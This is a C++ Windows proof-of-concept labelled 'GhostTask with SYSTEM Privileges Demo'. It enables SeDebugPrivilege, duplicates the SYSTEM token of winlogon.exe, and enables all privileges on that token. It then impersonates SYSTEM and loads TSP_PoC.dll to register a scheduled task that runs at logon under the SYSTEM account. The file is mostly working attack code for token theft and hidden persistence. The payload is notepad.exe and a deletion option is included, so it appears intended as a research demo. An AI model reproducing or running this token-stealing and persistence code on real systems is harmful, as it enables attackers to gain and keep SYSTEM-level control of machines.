#include <Windows.h>
#include <tchar.h>
#include <TlHelp32.h>
#include <strsafe.h>
#include <shellapi.h>
#include <iostream>

// Link against ntdll.lib for NtSetInformationToken
#pragma comment(lib, "ntdll.lib")

// --- TOKEN AND SECURITY DEFINES & TYPES ---
#define CLAIM L"Grzegorz was here :)"

#define TOKEN_SECURITY_ATTRIBUTE_TYPE_INVALID   0x00
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_INT64       0x01
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_UINT64      0x02
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_STRING      0x03
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_FQBN        0x04
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_SID         0x05
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_BOOLEAN     0x06
#define TOKEN_SECURITY_ATTRIBUTE_TYPE_OCTET_STRING 0x10

#define TOKEN_SECURITY_ATTRIBUTE_NON_INHERITABLE           0x0001
#define TOKEN_SECURITY_ATTRIBUTE_VALUE_CASE_SENSITIVE        0x0002
#define TOKEN_SECURITY_ATTRIBUTE_USE_FOR_DENY_ONLY           0x0004
#define TOKEN_SECURITY_ATTRIBUTE_DISABLED_BY_DEFAULT         0x0008
#define TOKEN_SECURITY_ATTRIBUTE_DISABLED                    0x0010
#define TOKEN_SECURITY_ATTRIBUTE_MANDATORY                   0x0020
#define TOKEN_SECURITY_ATTRIBUTE_COMPARE_IGNORE              0x0040
#define TOKEN_SECURITY_ATTRIBUTE_CUSTOM_FLAGS                0xffff0000

typedef struct _UNICODE_STRING
{
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING, * PUNICODE_STRING;

typedef struct _TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE
{
    ULONG64 Version;
    UNICODE_STRING Name;
} TOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE, * PTOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE;

typedef struct _TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE
{
    PVOID pValue;
    ULONG ValueLength;
} TOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE, * PTOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE;

typedef union _TOKEN_SECURITY_ATTRIBUTE_VALUE
{
    PLONG64 pInt64;
    PULONG64 pUint64;
    PUNICODE_STRING pString;
    PTOKEN_SECURITY_ATTRIBUTE_FQBN_VALUE pFqbn;
    PTOKEN_SECURITY_ATTRIBUTE_OCTET_STRING_VALUE pOctetString;
} TOKEN_SECURITY_ATTRIBUTE_VALUE, * PTOKEN_SECURITY_ATTRIBUTE_VALUE;

typedef struct _TOKEN_SECURITY_ATTRIBUTE_V1
{
    UNICODE_STRING Name;
    USHORT ValueType;
    USHORT Reserved;
    ULONG Flags;
    ULONG ValueCount;
    TOKEN_SECURITY_ATTRIBUTE_VALUE Values;
} TOKEN_SECURITY_ATTRIBUTE_V1, * PTOKEN_SECURITY_ATTRIBUTE_V1;

typedef struct _TOKEN_SECURITY_ATTRIBUTES_INFORMATION
{
    USHORT Version;
    USHORT Reserved;
    ULONG AttributeCount;
    TOKEN_SECURITY_ATTRIBUTE_V1 Attribute[ANYSIZE_ARRAY];
} TOKEN_SECURITY_ATTRIBUTES_INFORMATION, * PTOKEN_SECURITY_ATTRIBUTES_INFORMATION;

extern "C" __kernel_entry
NTSTATUS NtSetInformationToken(
    HANDLE TokenHandle,
    TOKEN_INFORMATION_CLASS TokenInformationClass,
    PVOID TokenInformation,
    ULONG TokenInformationLength
);

// --- DLL FUNCTION POINTERS ---
typedef int (*CreateTaskFunc)(const char*, const char*, const char*, const char*, const char*, unsigned short, int, int, int, unsigned short);
typedef int (*DeleteTaskFunc)(const char*, const char*);
typedef bool (*CheckPrivilegesFunc)();

// --- CORE HELPER FUNCTIONS ---

/**
 * Initialize a UNICODE_STRING structure with the provided source string.
 *
 * Args:
 *     DestinationString (PUNICODE_STRING): Pointer to the UNICODE_STRING to initialize
 *     SourceString (PCWSTR): Source wide string to copy from
 *
 * Returns:
 *     void: Function performs in-place initialization
 */
VOID InitUnicodeString(PUNICODE_STRING DestinationString, PCWSTR SourceString)
{
    USHORT length = (USHORT)(wcslen(SourceString) * sizeof(WCHAR));
    DestinationString->Buffer = const_cast<PWSTR>(SourceString);
    DestinationString->Length = length;
    DestinationString->MaximumLength = length + sizeof(UNICODE_NULL);
}

/**
 * Check if the current process is running with administrator privileges.
 *
 * Returns:
 *     bool: true if running as administrator, false otherwise
 */
bool IsRunningAsAdmin()
{
    BOOL fIsRunAsAdmin = FALSE;
    PSID pAdministratorsGroup = NULL;
    SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;

    if (AllocateAndInitializeSid(
        &NtAuthority, 2,
        SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0,
        &pAdministratorsGroup))
    {
        CheckTokenMembership(nullptr, pAdministratorsGroup, &fIsRunAsAdmin);
        FreeSid(pAdministratorsGroup);
    }
    return (fIsRunAsAdmin == TRUE);
}

/**
 * Attempt to elevate the current process to administrator privileges.
 *
 * Returns:
 *     void: Function either succeeds and restarts process, or reports failure
 */
void RunAsAdmin()
{
    if (IsRunningAsAdmin())
    {
        std::wcout << L"Already running with administrator privileges.\n";
        return;
    }

    wchar_t szPath[MAX_PATH] = { 0 };
    if (!GetModuleFileNameW(nullptr, szPath, ARRAYSIZE(szPath)))
    {
        std::wcout << L"GetModuleFileName failed: " << GetLastError() << std::endl;
        return;
    }

    SHELLEXECUTEINFO sei = { sizeof(sei) };
    sei.fMask = SEE_MASK_NO_CONSOLE | SEE_MASK_FLAG_DDEWAIT | SEE_MASK_FLAG_NO_UI;
    sei.lpVerb = L"runas";
    sei.lpFile = szPath;
    sei.lpParameters = nullptr;
    sei.lpDirectory = nullptr;
    sei.nShow = SW_NORMAL;

    if (!ShellExecuteExW(&sei))
    {
        DWORD dwError = GetLastError();
        if (dwError == ERROR_CANCELLED)
            std::wcout << L"User declined to elevate privileges." << std::endl;
        else
            std::wcout << L"Failed to elevate privileges. Error code: " << dwError << std::endl;
    }
    else
    {
        std::wcout << L"Relaunching as admin, exiting current process." << std::endl;
        ExitProcess(0);
    }
}

/**
 * Enable a specified privilege for the given token handle.
 *
 * Args:
 *     hToken (HANDLE): Handle to the token for privilege adjustment
 *     lpszPrivilege (LPCTSTR): Name of the privilege to enable
 *
 * Returns:
 *     BOOL: TRUE if privilege was successfully enabled, FALSE otherwise
 */
BOOL SetPrivilege(HANDLE hToken, LPCTSTR lpszPrivilege)
{
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!LookupPrivilegeValue(nullptr, lpszPrivilege, &luid))
    {
        _tprintf(_T("ERROR: LookupPrivilegeValue() returned %u\n"), GetLastError());
        return FALSE;
    }

    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), nullptr, nullptr))
    {
        _tprintf(_T("ERROR: AdjustTokenPrivileges() returned %u\n"), GetLastError());
        return FALSE;
    }

    if (GetLastError() == ERROR_NOT_ALL_ASSIGNED)
    {
        _tprintf(_T("ERROR: The token does not have the specified privilege. %u\n"), GetLastError());
        return FALSE;
    }
    return TRUE;
}

/**
 * Enable all available privileges for the specified token handle.
 *
 * Args:
 *     hTokenHandle (HANDLE): Handle to the token for privilege elevation
 *
 * Returns:
 *     DWORD: 0 on success, error code on failure
 */
DWORD EnableAllPrivs(HANDLE hTokenHandle)
{
    DWORD dwTokenPrivilegeBytes = 0;
    DWORD dwLastError = 0;
    PTOKEN_PRIVILEGES pPrivs = nullptr;
    BOOL bRes = FALSE;

    GetTokenInformation(hTokenHandle, TokenPrivileges, nullptr, 0, &dwTokenPrivilegeBytes);
    if (0 == dwTokenPrivilegeBytes)
    {
        dwLastError = GetLastError();
        _tprintf(_T("ERROR: GetTokenInformation() failed to obtain size. Error %u\r\n"), dwLastError);
        return dwLastError;
    }

    pPrivs = (PTOKEN_PRIVILEGES)LocalAlloc(LPTR, dwTokenPrivilegeBytes);
    if (!pPrivs)
    {
        _tprintf(_T("ERROR: Cannot allocate buffer.\r\n"));
        _exit(ERROR_NOT_ENOUGH_MEMORY);
    }

    bRes = GetTokenInformation(hTokenHandle, TokenPrivileges, pPrivs, dwTokenPrivilegeBytes, &dwTokenPrivilegeBytes);
    if (!bRes)
    {
        dwLastError = GetLastError();
        _tprintf(_T("ERROR: GetTokenInformation() returned %u\r\n"), dwLastError);
        LocalFree(pPrivs);
        return dwLastError;
    }

    for (DWORD i = 0; i < pPrivs->PrivilegeCount; i++)
    {
        pPrivs->Privileges[i].Attributes |= SE_PRIVILEGE_ENABLED;
    }

    bRes = AdjustTokenPrivileges(hTokenHandle, FALSE, pPrivs, 0, nullptr, nullptr);
    if (!bRes)
    {
        dwLastError = GetLastError();
        _tprintf(_T("ERROR: AdjustTokenPrivileges() returned %u\r\n"), dwLastError);
        LocalFree(pPrivs);
        return dwLastError;
    }
    LocalFree(pPrivs);
    return 0;
}

/**
 * Locate and return the Process ID of the winlogon.exe system process.
 *
 * Returns:
 *     DWORD: Process ID of winlogon.exe, or 0 if not found
 */
DWORD getWinLogonPID(void)
{
    PROCESSENTRY32 entry = { 0 };
    entry.dwSize = sizeof(PROCESSENTRY32);
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (Process32First(snapshot, &entry))
    {
        while (Process32Next(snapshot, &entry))
        {
            if (0 == _tcscmp(entry.szExeFile, _T("winlogon.exe")))
            {
                _tprintf(_T("Winlogon PID: %d\n"), entry.th32ProcessID);
                CloseHandle(snapshot);
                return entry.th32ProcessID;
            }
        }
    }
    CloseHandle(snapshot);
    return 0;
}

/**
 * Acquire a SYSTEM security token by duplicating from the winlogon process.
 *
 * Returns:
 *     HANDLE: Valid SYSTEM token handle on success, NULL on failure
 */
HANDLE GetSystemToken()
{
    DWORD winlogonPID = getWinLogonPID();
    if (winlogonPID == 0)
    {
        _tprintf(_T("Failed to find winlogon.exe process\n"));
        return NULL;
    }

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, winlogonPID);
    if (hProcess == NULL)
    {
        _tprintf(_T("Failed to open winlogon process: %u\n"), GetLastError());
        return NULL;
    }

    HANDLE hToken = NULL;
    if (!OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hToken))
    {
        _tprintf(_T("Failed to open winlogon token: %u\n"), GetLastError());
        CloseHandle(hProcess);
        return NULL;
    }

    CloseHandle(hProcess);

    HANDLE hNewToken = NULL;
    if (!DuplicateTokenEx(hToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &hNewToken))
    {
        _tprintf(_T("Failed to duplicate token: %u\n"), GetLastError());
        CloseHandle(hToken);
        return NULL;
    }

    CloseHandle(hToken);
    return hNewToken;
}

/**
 * Verify if the current process is running in SYSTEM security context.
 *
 * Returns:
 *     BOOL: TRUE if running as SYSTEM, FALSE otherwise
 */
BOOL VerifySystemContext()
{
    HANDLE hToken = NULL;
    BOOL result = FALSE;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        _tprintf(_T("Failed to open current process token for verification: %u\n"), GetLastError());
        return FALSE;
    }

    // Get token user information
    DWORD dwSize = 0;
    GetTokenInformation(hToken, TokenUser, NULL, 0, &dwSize);

    if (dwSize == 0) {
        _tprintf(_T("Failed to get token user size: %u\n"), GetLastError());
        CloseHandle(hToken);
        return FALSE;
    }

    PTOKEN_USER pTokenUser = (PTOKEN_USER)malloc(dwSize);
    if (!pTokenUser) {
        _tprintf(_T("Failed to allocate memory for token user\n"));
        CloseHandle(hToken);
        return FALSE;
    }

    if (GetTokenInformation(hToken, TokenUser, pTokenUser, dwSize, &dwSize)) {
        // Create well-known SYSTEM SID for comparison
        SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
        PSID systemSid = NULL;

        if (AllocateAndInitializeSid(&ntAuthority, 1, SECURITY_LOCAL_SYSTEM_RID,
            0, 0, 0, 0, 0, 0, 0, &systemSid)) {
            result = EqualSid(pTokenUser->User.Sid, systemSid);
            FreeSid(systemSid);
        }
        else {
            _tprintf(_T("Failed to create SYSTEM SID: %u\n"), GetLastError());
        }
    }
    else {
        _tprintf(_T("Failed to get token user information: %u\n"), GetLastError());
    }

    free(pTokenUser);
    CloseHandle(hToken);
    return result;
}

/**
 * Execute task creation with proper SYSTEM impersonation and comprehensive error handling.
 *
 * Args:
 *     hSystemToken (HANDLE): Valid SYSTEM token for impersonation
 *     CreateTask (CreateTaskFunc): Function pointer to task creation routine
 *     CheckPrivileges (CheckPrivilegesFunc): Function pointer to privilege verification
 *
 * Returns:
 *     int: 0 on success, negative value on failure
 */
int ExecuteTaskCreationWithSystemPrivileges(
    HANDLE hSystemToken,
    CreateTaskFunc CreateTask,
    CheckPrivilegesFunc CheckPrivileges
) {
    // Step 1: Impersonate SYSTEM user
    std::wcout << L"[STEP 1] Attempting SYSTEM impersonation..." << std::endl;

    if (!ImpersonateLoggedOnUser(hSystemToken)) {
        DWORD dwError = GetLastError();
        std::wcout << L"CRITICAL: Failed to impersonate SYSTEM user. Error: " << dwError << std::endl;

        // Provide specific error context
        switch (dwError) {
        case ERROR_INVALID_HANDLE:
            std::wcout << L"  Reason: Invalid token handle" << std::endl;
            break;
        case ERROR_ACCESS_DENIED:
            std::wcout << L"  Reason: Access denied - insufficient privileges" << std::endl;
            break;
        case ERROR_PRIVILEGE_NOT_HELD:
            std::wcout << L"  Reason: Required privilege not held" << std::endl;
            break;
        default:
            std::wcout << L"  Reason: Unknown error code" << std::endl;
            break;
        }
        return -1;
    }

    std::wcout << L"SUCCESS: SYSTEM impersonation established." << std::endl;

    // Step 2: Verify security context
    std::wcout << L"[STEP 2] Verifying security context..." << std::endl;

    if (VerifySystemContext()) {
        std::wcout << L"CONFIRMED: Process is running in SYSTEM security context." << std::endl;
    }
    else {
        std::wcout << L"WARNING: Context verification failed - may not be in SYSTEM context." << std::endl;
    }

    // Step 3: Verify privileges through DLL
    std::wcout << L"[STEP 3] Checking DLL privilege verification..." << std::endl;

    if (CheckPrivileges()) {
        std::wcout << L"CONFIRMED: DLL reports SYSTEM privileges are active." << std::endl;
    }
    else {
        std::wcout << L"WARNING: DLL reports insufficient privileges." << std::endl;
        std::wcout << L"  Continuing with task creation attempt..." << std::endl;
    }

    // Step 4: Execute task creation with enhanced error handling
    std::wcout << L"[STEP 4] Creating scheduled task..." << std::endl;

    int taskResult = CreateTask(
        nullptr,                    // Computer name (local)
        "NotepadAtLogon_SYSTEM",   // Task name
        "notepad.exe",             // Executable path
        "",                        // Command arguments (none)
        "SYSTEM",                  // User account
        3,                         // Schedule type (logon trigger)
        0, 0, 0, 0                 // Unused parameters for logon trigger
    );

    // Step 5: Process results and provide diagnostic information
    if (taskResult == 0) {
        std::wcout << L"SUCCESS: Scheduled task created successfully!" << std::endl;
        std::wcout << L"  Task Name: NotepadAtLogon_SYSTEM" << std::endl;
        std::wcout << L"  Trigger: User logon" << std::endl;
        std::wcout << L"  User Context: SYSTEM" << std::endl;
        std::wcout << L"  Executable: notepad.exe" << std::endl;
    }
    else {
        DWORD dwLastError = GetLastError();
        std::wcout << L"FAILED: Task creation unsuccessful." << std::endl;
        std::wcout << L"  CreateTask return code: " << taskResult << std::endl;
        std::wcout << L"  GetLastError code: " << dwLastError << std::endl;

        // Provide diagnostic suggestions
        std::wcout << L"[DIAGNOSTIC] Possible failure reasons:" << std::endl;
        if (dwLastError == ERROR_ACCESS_DENIED) {
            std::wcout << L"  - Insufficient privileges for task scheduler operations" << std::endl;
            std::wcout << L"  - Task Scheduler service may be disabled" << std::endl;
        }
        else if (dwLastError == ERROR_INVALID_PARAMETER) {
            std::wcout << L"  - Invalid parameters passed to task creation function" << std::endl;
        }
        else {
            std::wcout << L"  - Unknown error occurred during task creation" << std::endl;
        }

        std::wcout << L"[SUGGESTION] Try these troubleshooting steps:" << std::endl;
        std::wcout << L"  1. Verify Task Scheduler service is running" << std::endl;
        std::wcout << L"  2. Check if task name already exists" << std::endl;
        std::wcout << L"  3. Validate DLL implementation and parameters" << std::endl;
    }

    // Step 6: Cleanup - Revert impersonation
    std::wcout << L"[CLEANUP] Reverting impersonation..." << std::endl;

    if (!RevertToSelf()) {
        DWORD dwError = GetLastError();
        std::wcout << L"WARNING: Failed to revert impersonation. Error: " << dwError << std::endl;
        std::wcout << L"  This may leave the process in an inconsistent security state." << std::endl;
    }
    else {
        std::wcout << L"SUCCESS: Impersonation reverted successfully." << std::endl;
    }

    return taskResult;
}

/**
 * Main program entry point - orchestrates the complete SYSTEM token acquisition
 * and task creation workflow.
 *
 * Returns:
 *     int: Program exit code (0 on success)
 */
int main() {
    std::wcout << L"=== GhostTask with SYSTEM Privileges Demo ===" << std::endl;

    // Step 1: Ensure we're running as Administrator
    if (!IsRunningAsAdmin())
    {
        std::wcout << L"Not running as administrator. Attempting to elevate..." << std::endl;
        RunAsAdmin();
        return 0; // Will exit if elevation succeeds
    }

    std::wcout << L"Running with administrator privileges." << std::endl;

    // Step 2: Enable debug privileges to access other processes
    HANDLE hCurrentToken = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hCurrentToken))
    {
        std::wcout << L"Failed to open current process token: " << GetLastError() << std::endl;
        return -1;
    }

    if (!SetPrivilege(hCurrentToken, SE_DEBUG_NAME))
    {
        std::wcout << L"Failed to enable debug privilege" << std::endl;
        CloseHandle(hCurrentToken);
        return -1;
    }

    std::wcout << L"Debug privilege enabled." << std::endl;

    // Step 3: Get SYSTEM token from winlogon process
    HANDLE hSystemToken = GetSystemToken();
    if (hSystemToken == NULL)
    {
        std::wcout << L"Failed to obtain SYSTEM token. Continuing with current token..." << std::endl;
        hSystemToken = hCurrentToken;
    }
    else
    {
        std::wcout << L"Successfully obtained SYSTEM token." << std::endl;
        CloseHandle(hCurrentToken);
    }

    // Step 4: Enable all privileges on the SYSTEM token
    DWORD result = EnableAllPrivs(hSystemToken);
    if (result == 0)
    {
        std::wcout << L"All privileges enabled on token." << std::endl;
    }
    else
    {
        std::wcout << L"Warning: Failed to enable all privileges: " << result << std::endl;
    }

    // Step 5: Load the GhostTask DLL
    HMODULE hDll = LoadLibrary(L"TSP_PoC.dll");
    if (!hDll) {
        std::wcerr << L"Failed to load TSP_PoC.dll: " << GetLastError() << std::endl;
        CloseHandle(hSystemToken);
        return -1;
    }

    std::wcout << L"Successfully loaded TSP_PoC.dll" << std::endl;

    // Step 6: Get function pointers from DLL
    CreateTaskFunc CreateTask = (CreateTaskFunc)GetProcAddress(hDll, "CreateScheduledTask");
    DeleteTaskFunc DeleteTask = (DeleteTaskFunc)GetProcAddress(hDll, "DeleteScheduledTask");
    CheckPrivilegesFunc CheckPrivileges = (CheckPrivilegesFunc)GetProcAddress(hDll, "CheckSystemPrivileges");

    if (!CreateTask || !DeleteTask || !CheckPrivileges) {
        std::wcerr << L"Failed to get function addresses from DLL" << std::endl;
        FreeLibrary(hDll);
        CloseHandle(hSystemToken);
        return -1;
    }

    std::wcout << L"Successfully loaded DLL functions" << std::endl;

    // Step 7: Execute enhanced task creation with comprehensive error handling
    std::wcout << L"\n=== ENHANCED TASK CREATION SEQUENCE ===" << std::endl;

    int taskResult = ExecuteTaskCreationWithSystemPrivileges(
        hSystemToken,
        CreateTask,
        CheckPrivileges
    );

    // Step 8: Post-execution guidance
    if (taskResult == 0) {
        std::wcout << L"\n=== TASK CREATION SUCCESSFUL ===" << std::endl;
        std::wcout << L"Next steps:" << std::endl;
        std::wcout << L"1. Restart Task Scheduler service:" << std::endl;
        std::wcout << L"   net stop schedule && net start schedule" << std::endl;
        std::wcout << L"2. Verify task in Task Scheduler MMC" << std::endl;
        std::wcout << L"3. Test by logging off and back on" << std::endl;

        std::wcout << L"\nTo delete this task:" << std::endl;
        std::wcout << L"   schtasks /delete /tn \"NotepadAtLogon_SYSTEM\" /f" << std::endl;
    }
    else {
        std::wcout << L"\n=== TASK CREATION FAILED ===" << std::endl;
        std::wcout << L"Review the diagnostic information above." << std::endl;
        std::wcout << L"Consider alternative approaches or verify DLL implementation." << std::endl;
    }

    // Step 9: Interactive deletion option
    std::wcout << L"\nPress 'D' and Enter to delete the task, or any other key to exit: ";
    wchar_t choice;
    std::wcin >> choice;

    if (choice == L'D' || choice == L'd') {
        std::wcout << L"Deleting the task..." << std::endl;
        int deleteResult = DeleteTask(nullptr, "NotepadAtLogon_SYSTEM");
        if (deleteResult == 0) {
            std::wcout << L"Task deleted successfully!" << std::endl;
        }
        else {
            std::wcout << L"Failed to delete task. Error code: " << deleteResult << std::endl;
        }
    }

    // Step 10: Cleanup and program termination
    FreeLibrary(hDll);
    CloseHandle(hSystemToken);

    std::wcout << L"Program completed. Press Enter to exit..." << std::endl;
    std::wcin.ignore();
    std::wcin.get();

    return 0;
}
